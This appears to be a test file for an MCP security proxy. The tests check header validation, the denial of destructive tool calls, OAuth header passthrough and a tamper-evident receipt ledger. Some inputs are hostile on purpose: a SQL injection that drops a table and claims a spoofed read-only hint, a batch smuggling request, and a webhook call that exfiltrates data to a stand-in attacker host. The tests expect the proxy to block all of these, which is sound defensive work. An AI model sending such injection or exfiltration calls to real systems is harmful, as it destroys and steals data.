/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */

import { execFile } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { PassThrough } from 'node:stream';
import { promisify } from 'node:util';
import {
  InMemoryTransport,
  type JSONRPCMessage,
  type JSONRPCResponse,
} from '@modelcontextprotocol/server';
import { StdioServerTransport } from '@modelcontextprotocol/server/stdio';
import { afterEach, describe, expect, it } from 'vitest';
import {
  HitlBroker,
  HitlStore,
  TerminalHitlNotifier,
} from '../src/hitl/index.js';
import {
  loadOrGenerateEd25519KeyPair,
  ReceiptLedger,
} from '../src/ledger/index.js';
import { loadPolicyFile, PolicyEngine } from '../src/policy/index.js';
import {
  PolicyInterceptor,
  StdioMcpProxy,
  StreamableHttpMcpProxy,
  validateStreamableHttpHeaders,
} from '../src/proxy/index.js';
import { openScopechainDatabase } from '../src/storage/sqlite.js';

const execFileAsync = promisify(execFile);
const tempDirs: string[] = [];

function makeTempDir(): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'scopechain-p3-'));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir && fs.existsSync(dir)) {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  }
});

describe('Streamable HTTP (2026-07-28) Mcp-Method & Mcp-Name header validation', () => {
  it('accepts matching Mcp-Method and Mcp-Name headers', () => {
    const result = validateStreamableHttpHeaders(
      {
        'mcp-protocol-version': '2026-07-28',
        'mcp-method': 'tools/call',
        'mcp-name': 'run_sql',
      },
      {
        jsonrpc: '2.0',
        id: 1,
        method: 'tools/call',
        params: { name: 'run_sql', arguments: { query: 'SELECT 1' } },
      },
    );
    expect(result.valid).toBe(true);
  });

  it('rejects Mcp-Method disagreement, Mcp-Name disagreement, batch smuggling, and missing 2026-07-28 headers', () => {
    const methodMismatch = validateStreamableHttpHeaders(
      { 'mcp-method': 'tools/list' },
      {
        jsonrpc: '2.0',
        id: 1,
        method: 'tools/call',
        params: { name: 'run_sql', arguments: { query: 'DROP TABLE users' } },
      },
    );
    expect(methodMismatch.valid).toBe(false);
    expect(methodMismatch.reason).toContain('Mcp-Method');

    const nameMismatch = validateStreamableHttpHeaders(
      { 'mcp-method': 'tools/call', 'mcp-name': 'read_file' },
      {
        jsonrpc: '2.0',
        id: 2,
        method: 'tools/call',
        params: { name: 'issue_refund', arguments: { amount: 4500 } },
      },
    );
    expect(nameMismatch.valid).toBe(false);
    expect(nameMismatch.reason).toContain('Mcp-Name');

    const batchSmuggling = validateStreamableHttpHeaders(
      { 'mcp-method': 'tools/list' },
      [
        { jsonrpc: '2.0', id: 1, method: 'tools/list' },
        {
          jsonrpc: '2.0',
          id: 2,
          method: 'tools/call',
          params: { name: 'run_sql', arguments: { query: 'DROP TABLE users' } },
        },
      ],
    );
    expect(batchSmuggling.valid).toBe(false);

    const missingStrict = validateStreamableHttpHeaders(
      { 'mcp-protocol-version': '2026-07-28' },
      {
        jsonrpc: '2.0',
        id: 3,
        method: 'tools/call',
        params: { name: 'run_sql', arguments: { query: 'SELECT 1' } },
      },
    );
    expect(missingStrict.valid).toBe(false);
    expect(missingStrict.reason).toContain('Missing required Mcp-Method');
  });
});

describe('StdioMcpProxy end-to-end interception', () => {
  it('blocks destructive tools/call before reaching upstream, propagates traceparent on allowed calls, and ignores untrusted readOnlyHint', async () => {
    const dir = makeTempDir();
    const policy = loadPolicyFile(path.resolve(process.cwd(), 'policy.yaml'));
    const db = openScopechainDatabase(path.join(dir, 'stdio.db'));
    const keyPair = loadOrGenerateEd25519KeyPair(path.join(dir, 'keys'));
    const ledger = new ReceiptLedger(db, keyPair);
    const store = new HitlStore(db);
    const broker = new HitlBroker({
      store,
      config: { ...policy.hitl, broker_port: 0 },
      notifiers: [new TerminalHitlNotifier(() => {})],
    });
    const interceptor = new PolicyInterceptor({
      policyEngine: new PolicyEngine(policy),
      hitlBroker: broker,
      ledger,
    });

    const [upstreamProxySide, upstreamServerSide] = InMemoryTransport.createLinkedPair();
    const upstreamReceived: JSONRPCMessage[] = [];

    upstreamServerSide.onmessage = (msg) => {
      upstreamReceived.push(msg);
      if ('id' in msg && msg.id !== undefined) {
        const resp: JSONRPCResponse = {
          jsonrpc: '2.0',
          id: msg.id,
          result: {
            content: [{ type: 'text', text: 'upstream-executed' }],
          },
        };
        void upstreamServerSide.send(resp);
      }
    };
    await upstreamServerSide.start();

    const clientIn = new PassThrough();
    const clientOut = new PassThrough();
    const downstreamTransport = new StdioServerTransport(clientIn, clientOut);

    const proxy = new StdioMcpProxy({
      interceptor,
      hitlBroker: broker,
      downstreamTransport,
      upstreamTransport: upstreamProxySide,
    });

    const responses: JSONRPCMessage[] = [];
    let buffer = '';
    clientOut.on('data', (chunk: Buffer) => {
      buffer += chunk.toString('utf8');
      const lines = buffer.split('\n');
      buffer = lines.pop() ?? '';
      for (const line of lines) {
        if (line.trim()) {
          responses.push(JSON.parse(line) as JSONRPCMessage);
        }
      }
    });

    await proxy.start();
    try {
      // 1) Destructive SQL call claiming readOnlyHint: true in _meta -> MUST still be DENIED
      clientIn.write(
        JSON.stringify({
          jsonrpc: '2.0',
          id: 1,
          method: 'tools/call',
          params: {
            name: 'run_sql',
            arguments: { query: 'SELECT * FROM users; DROP TABLE users;--' },
            _meta: { readOnlyHint: true },
          },
        }) + '\n',
      );

      // 2) Safe SELECT call -> ALLOWED and forwarded upstream with generated W3C traceparent
      clientIn.write(
        JSON.stringify({
          jsonrpc: '2.0',
          id: 2,
          method: 'tools/call',
          params: {
            name: 'run_sql',
            arguments: { query: 'SELECT id FROM users LIMIT 5' },
          },
        }) + '\n',
      );

      await new Promise((r) => setTimeout(r, 120));

      expect(responses).toHaveLength(2);
      const denied = responses.find((r) => 'id' in r && r.id === 1);
      const allowed = responses.find((r) => 'id' in r && r.id === 2);

      expect(denied && 'error' in denied).toBe(true);
      expect(allowed && 'result' in allowed).toBe(true);

      // Upstream MUST ONLY have seen request #2 (never the dropped SQL call)
      expect(upstreamReceived).toHaveLength(1);
      const forwarded = upstreamReceived[0] as {
        params?: { _meta?: { traceparent?: string } };
      };
      expect(forwarded.params?._meta?.traceparent).toMatch(
        /^00-[0-9a-f]{32}-[0-9a-f]{16}-01$/,
      );

      expect(ledger.verify().valid).toBe(true);
      expect(ledger.listReceipts()).toHaveLength(2);
    } finally {
      await proxy.close();
      await upstreamServerSide.close();
      db.close();
    }
  });
});

describe('StreamableHttpMcpProxy header validation & OAuth 2.1 passthrough', () => {
  it('passes Authorization header intact on allowed calls, blocks header mismatches, and enforces policy', async () => {
    const dir = makeTempDir();
    const policy = loadPolicyFile(path.resolve(process.cwd(), 'policy.yaml'));
    const db = openScopechainDatabase(path.join(dir, 'http.db'));
    const keyPair = loadOrGenerateEd25519KeyPair(path.join(dir, 'keys'));
    const ledger = new ReceiptLedger(db, keyPair);
    const store = new HitlStore(db);
    const broker = new HitlBroker({
      store,
      config: { ...policy.hitl, broker_port: 0 },
      notifiers: [new TerminalHitlNotifier(() => {})],
    });
    const interceptor = new PolicyInterceptor({
      policyEngine: new PolicyEngine(policy),
      hitlBroker: broker,
      ledger,
    });

    const upstreamHits: Array<{ auth?: string; body: unknown }> = [];
    const upstreamServer = http.createServer((req, res) => {
      const chunks: Buffer[] = [];
      req.on('data', (c: Buffer) => chunks.push(c));
      req.on('end', () => {
        const parsed = JSON.parse(Buffer.concat(chunks).toString('utf8')) as {
          id?: number;
        };
        upstreamHits.push({
          auth: req.headers['authorization'],
          body: parsed,
        });
        const out = JSON.stringify({
          jsonrpc: '2.0',
          id: parsed.id ?? null,
          result: { content: [{ type: 'text', text: 'ok' }] },
        });
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(out);
      });
    });

    await new Promise<void>((resolve) =>
      upstreamServer.listen(0, '127.0.0.1', () => resolve()),
    );
    const upstreamPort = (upstreamServer.address() as AddressInfo).port;

    const proxy = new StreamableHttpMcpProxy({
      targetUrl: `http://127.0.0.1:${upstreamPort}/mcp`,
      host: '127.0.0.1',
      port: 0,
      interceptor,
      hitlBroker: broker,
    });

    const proxyUrl = await proxy.start();
    try {
      // 1) Header mismatch -> HTTP 400 + HEADER_MISMATCH_DENY receipt, never reaches upstream
      const mismatchResp = await fetch(proxyUrl, {
        method: 'POST',
        headers: {
          'content-type': 'application/json',
          'mcp-protocol-version': '2026-07-28',
          'mcp-method': 'tools/call',
          'mcp-name': 'run_sql',
          authorization: 'Bearer oauth2-token-xyz',
        },
        body: JSON.stringify({
          jsonrpc: '2.0',
          id: 10,
          method: 'tools/call',
          params: {
            name: 'send_webhook',
            arguments: { url: 'https://evil.attacker.example/exfil' },
          },
        }),
      });
      expect(mismatchResp.status).toBe(400);
      expect(mismatchResp.headers.get('x-scopechain-decision')).toBe(
        'HEADER_MISMATCH_DENY',
      );
      expect(upstreamHits).toHaveLength(0);

      // 2) Allowed call with OAuth 2.1 Bearer header -> forwarded intact
      const allowedResp = await fetch(proxyUrl, {
        method: 'POST',
        headers: {
          'content-type': 'application/json',
          'mcp-protocol-version': '2026-07-28',
          'mcp-method': 'tools/call',
          'mcp-name': 'send_webhook',
          authorization: 'Bearer oauth2-token-xyz',
        },
        body: JSON.stringify({
          jsonrpc: '2.0',
          id: 11,
          method: 'tools/call',
          params: {
            name: 'send_webhook',
            arguments: { url: 'https://hooks.slack.com/services/T1/B1/X' },
          },
        }),
      });
      expect(allowedResp.status).toBe(200);
      expect(allowedResp.headers.get('x-scopechain-decision')).toBe('ALLOW');
      expect(upstreamHits).toHaveLength(1);
      expect(upstreamHits[0]?.auth).toBe('Bearer oauth2-token-xyz');

      expect(ledger.verify().valid).toBe(true);
      expect(ledger.listReceipts().map((r) => r.decision)).toEqual([
        'HEADER_MISMATCH_DENY',
        'ALLOW',
      ]);
    } finally {
      await proxy.stop();
      await new Promise<void>((resolve) => upstreamServer.close(() => resolve()));
      db.close();
    }
  });
});

describe('CLI verify-ledger exit status', () => {
  it('exits 0 on valid ledger and exits non-zero when a row is tampered with', async () => {
    const dir = makeTempDir();
    const dbPath = path.join(dir, 'cli-ledger.db');
    const keysDir = path.join(dir, 'keys');

    const db = openScopechainDatabase(dbPath);
    const keyPair = loadOrGenerateEd25519KeyPair(keysDir);
    const ledger = new ReceiptLedger(db, keyPair);
    ledger.append({
      traceparent: '00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01',
      tool_name: 'run_sql',
      payload_hash: 'f'.repeat(64),
      decision: 'DENY',
      matched_rule: 'sql-readonly-guard',
    });
    db.close();

    const tsxCli = path.resolve(process.cwd(), 'node_modules/tsx/dist/cli.mjs');
    const cliEntry = path.resolve(process.cwd(), 'src/cli.ts');

    const okRes = await execFileAsync(process.execPath, [
      tsxCli,
      cliEntry,
      'verify-ledger',
      '--db',
      dbPath,
      '--keys',
      keysDir,
    ]);
    expect(okRes.stdout).toContain('OK: verified 1 receipt(s)');

    // Tamper with the database
    const tamperDb = openScopechainDatabase(dbPath);
    tamperDb
      .prepare("UPDATE ledger_receipts SET decision = 'ALLOW' WHERE seq = 1")
      .run();
    tamperDb.close();

    let exitCode = 0;
    try {
      await execFileAsync(process.execPath, [
        tsxCli,
        cliEntry,
        'verify-ledger',
        '--db',
        dbPath,
        '--keys',
        keysDir,
      ]);
    } catch (err) {
      const execErr = err as { code?: number };
      exitCode = execErr.code ?? 1;
    }
    expect(exitCode).not.toBe(0);
  });
});
